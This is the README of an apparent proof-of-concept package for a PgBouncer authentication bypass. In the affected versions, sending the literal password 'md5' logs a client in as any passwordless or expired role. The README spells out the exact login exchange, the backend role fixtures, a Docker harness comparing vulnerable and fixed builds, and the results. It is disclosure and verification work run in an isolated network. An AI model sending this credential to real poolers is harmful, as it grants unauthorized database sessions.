# CVE-2026-145678 — PgBouncer accepts `"md5"` as a password when `auth_query` returns NULL

PgBouncer 1.6.0 – 1.26.1 stores the three-byte literal string `md5` as a
user's password when `auth_query` returns SQL NULL for that user. Because that
string is not a 35-byte MD5 secret, the pooler treats it as a *plaintext*
password, so a client that offers the password `md5` logs in as that user.

A NULL result is exactly what the default `auth_query` returns for a role whose
password has expired (`rolvaliduntil < now()`) or for a role created without a
password. The bug therefore re-opens the expired-role hole that CVE-2025-2291
closed, and lets anyone who knows such a role name log in without credentials.

| | |
|---|---|
| Product | PgBouncer (PostgreSQL connection pooler), `auth_user` + `auth_query` |
| Bug class | authentication bypass / CWE-287 (improper authentication) |
| Vulnerable | 1.6.0 – 1.26.1 (tested: 1.26.1, commit `f03e9bf`) |
| Fixed | 1.26.2 (tested: `b346c7d`, fix `d297aaa` / master `bf40512`) |
| Auth required | none; only the name of a passwordless or expired role |
| Impact | log in as that role through the pooler (a session in the backend as that role) |
| PoC type | Docker Compose: PostgreSQL 16.4 backend with `auth_query`, PgBouncer 1.26.1 / 1.26.1+fix / 1.26.2 (md5) and 1.26.1 / 1.26.2 (plain), raw wire-protocol probe |

## Quick start

```sh
./verify.sh              # build, run the credential matrix, emit result.json, exit 0 on PASS
cat result.json          # structured observations, checks, evidence_digest
```

`verify.sh` builds three PgBouncer trees from the pinned upstream tags, starts
five pooler instances behind the same `auth_query` configuration, and replays
the same credential matrix against all of them. Docker (with compose) and
network access at *build* time are required to fetch the PgBouncer sources; the
runtime network is an internal, target-only compose network.

Manual run:

```sh
docker compose build
docker compose up -d pg pgb-vuln pgb-patched pgb-fixed pgb-vuln-plain pgb-fixed-plain
docker compose run --rm --no-deps -T client
docker compose down -v
```

## The request that should not work

```text
StartupMessage: user=nopwuser   database=postgres   (or user=expireduser)
AuthenticationMD5Password -> PasswordMessage "md5" (the literal sentinel string)
Query: SELECT current_user, session_user
```

Backend fixture (`pg/init.sql`):

```sql
SET password_encryption = 'md5';
CREATE ROLE alice       LOGIN PASSWORD 'alicepasswd';          -- control
CREATE ROLE nopwuser    LOGIN;                                 -- rolpassword IS NULL
CREATE ROLE expireduser LOGIN PASSWORD 'expiredpasswd';
ALTER ROLE expireduser VALID UNTIL '1999-01-01 00:00:00+00';   -- rolvaliduntil < now()
```

`pswcheck` is the `auth_user`; the target roles have no `auth_file` entry, so
every login for them goes through the default `auth_query`:

```sql
SELECT rolname, CASE WHEN rolvaliduntil < now() THEN NULL ELSE rolpassword END
  FROM pg_authid WHERE rolname=$1 AND rolcanlogin
```

## Observed vulnerable / fixed delta

| probe (password sent) | 1.26.1 | 1.26.1 + fix | 1.26.2 |
|---|---|---|---|
| `nopwuser` / `md5` | **AuthenticationOk**, session as `nopwuser` | `FATAL: password authentication failed` | `FATAL: password authentication failed` |
| `expireduser` / `md5` | **AuthenticationOk**, session as `expireduser` | rejected | rejected |
| `nopwuser` / `notmd5` | rejected | rejected | rejected |
| `alice` / `alicepasswd` (control) | accepted | accepted | accepted |
| `alice` / `wrongpasswd` (control) | rejected | rejected | rejected |
| `expireduser` / `expiredpasswd` (control) | rejected | rejected | rejected |
| `nopwuser` / `md5` over cleartext auth | **accepted** | — | rejected |

Only the literal sentinel string works: once `auth_query` returns NULL, any
other password is rejected, which is why the pre-fix pooler looks healthy.

Vulnerable pooler log (`expected/vulnerable.log`):

```text
LOG C-0x...: postgres/nopwuser@172.20.0.8:52614 login attempt: db=postgres user=nopwuser tls=no replication=no
LOG S-0x...: postgres/nopwuser@172.20.0.2:5432 new connection to server (from 172.20.0.5:42088)
```

Fixed pooler log (`expected/fixed.log`):

```text
LOG C-0x...: postgres/nopwuser@172.20.0.8:37828 login attempt: db=postgres user=nopwuser tls=no replication=no
WARNING C-0x...: postgres/nopwuser@172.20.0.8:37828 pooler error: password authentication failed
```

## Files

```text
Dockerfile                        pgbouncer build (ARG tag/commit/patch) + runtime
docker-compose.yml                pg, pgb-vuln, pgb-patched, pgb-fixed, pgb-vuln-plain, pgb-fixed-plain, client
pg/                               PostgreSQL 16.4 backend: authdb, auth_user pswcheck, roles
client/probe.py                   minimal PostgreSQL wire-protocol probe (trust/md5/cleartext)
client/drive.py                   readiness wait + credential matrix
pgbouncer.ini                     auth_type = md5 (primary configuration)
pgbouncer-password.ini            auth_type = plain (same auth_query, second verification path)
userlist.txt                      auth_file: the auth_user only
fix-auth-query-null-password.patch  upstream fix for src/client.c (the 1.26.2 change)
verify.sh                         deterministic harness; writes result.json
expected/                         captured matrix + pooler logs
```

## Scope and caveats

* `auth_query` must be in use (`auth_user` set, target user absent from
  `auth_file`). That is the documented way to authenticate against the backend's
  role table; the roles created without a password and expired roles are the
  ones the default query turns into NULL.
* The literal `md5` is accepted as a password for those roles only. Roles with a
  usable password keep their own credentials, and the expired role's real
  password is rejected before and after the fix.
* `plain` and `md5` client auth are exercised here. `scram-sha-256` has the same
  root cause, but the fixed SCRAM behaviour also needs the companion commit
  `8b0b641` ("Reject SCRAM login with an empty stored password"), which is in
  1.26.2; it is covered by the upstream regression tests rather than by this
  harness.
* No sanitizer signature: this is a logic bug. The machine-checkable
  observation is the authentication result, the session role returned by the
  backend, and the pooler log delta.
* `verify.sh` rebuilds both tags on every run; with a warm Docker cache a run
  takes well under a minute, from scratch a few minutes.

## Safety

Internal compose network only (no egress), no published ports, no host mounts,
no privileged containers, `cap_drop: ALL`, `no-new-privileges`, non-root users,
fixed test-fixture passwords only (no real secrets).
